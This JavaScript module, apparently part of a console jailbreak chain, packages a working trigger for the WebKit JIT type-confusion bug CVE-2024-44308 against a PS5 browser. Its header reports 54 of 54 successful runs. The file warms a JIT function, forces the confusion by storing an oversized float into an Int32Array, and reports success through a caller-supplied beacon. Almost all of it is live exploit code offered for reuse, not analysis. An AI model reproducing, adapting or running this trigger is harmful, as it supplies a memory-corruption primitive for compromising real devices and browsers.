// lib44308.js - CVE-2024-44308 confusion trigger, extracted verbatim from
// exploit/p593_44308.html (54/54 CONFUSE-OK.ISVALS on PS5 14.10, 2026-11-21).
// T44308.fire(bc) -> true when the confused return is exactly the `vals` object
// (ISVALS signature = ret==&JSCell(vals), the ghost-slot artifact).
// Beacon callback bc(tag) supplied by caller. Oracle-only world: NO face.style.
var T44308=(function(){
var sab,intArray;
try{ sab=new ArrayBuffer(4,{maxByteLength:8}); intArray=new Int32Array(sab);}catch(e){}
f64=new Float64Array(2);u32=new Uint32Array(f64.buffer);
floatArray=new Array(2);floatArray[0]=1337.1337;
var container={a:1337.1337,b:1337.1337,c:1337.1337,d:1337.1337};
var vals=new Array(32).fill({toString:function(){floatArray[1]=container;return "boxed like a fish";}});
var svals=new Array(33);for(var qi=0;qi<=32;qi++)svals[qi]=133700+qi;
function __ni(f){return f;}
function opt1(ary, ary1, woot) {
  let a, b, c, d, e, f, g, h, i, l;
  l = [1, 2];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  b = {};
  c = {};
  d = { a: ary1 };
  e = {};
  f = {};
  g = {};
  h = {};

  // This is the only line that differs from Todesco's code.
  //
  // That's because our trigger is different. Rather than a call to
  // `String.prototype.slice()`, we store a large float into an int typed array.
  intArray[0] = ary;

  floatArray[0];
  String(d.a);
  b = f64[0] = floatArray[1];
  u32[0] += 0x18;
  floatArray[1] = f64[0];

  e.a = a;
  f.a = a;
  g.a = a;
  h.a = a;
  return d.a;
}
function opt(ary, ary1, woot) {
  let a, b, c, d, e, f, g, h, i, l;
  l = [1, 2];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  l[0];
  l[1];
  b = {};
  c = {};
  d = { a: ary1 };
  e = {};
  f = {};
  g = {};
  h = {};

  // This is the only line that differs from Todesco's code.
  //
  // That's because our trigger is different. Rather than a call to
  // `String.prototype.slice()`, we store a large float into an int typed array.
  intArray[0] = ary;

  floatArray[0];
  String(d.a);
  b = f64[0] = floatArray[1];
  u32[0] += 0x18;
  floatArray[1] = f64[0];

  e.a = a;
  f.a = a;
  g.a = a;
  h.a = a;
  return d.a;
}
function fire44308(bc){
  var ret;
  try{
    for(var i=0;i<10000;++i)opt1(i+1337.1337,container);
    ret=opt(13371337133713371337.1337,vals,container);
    var ok=(ret===vals);
    bc('T44308-FIRE-'+(ok?'OK.ISVALS':'NO'));
    return ok;
  }catch(e){bc('T44308-FIRE-ERR-'+String(e.message||e).slice(0,30));return false;}
}
return {fire:fire44308};
})();
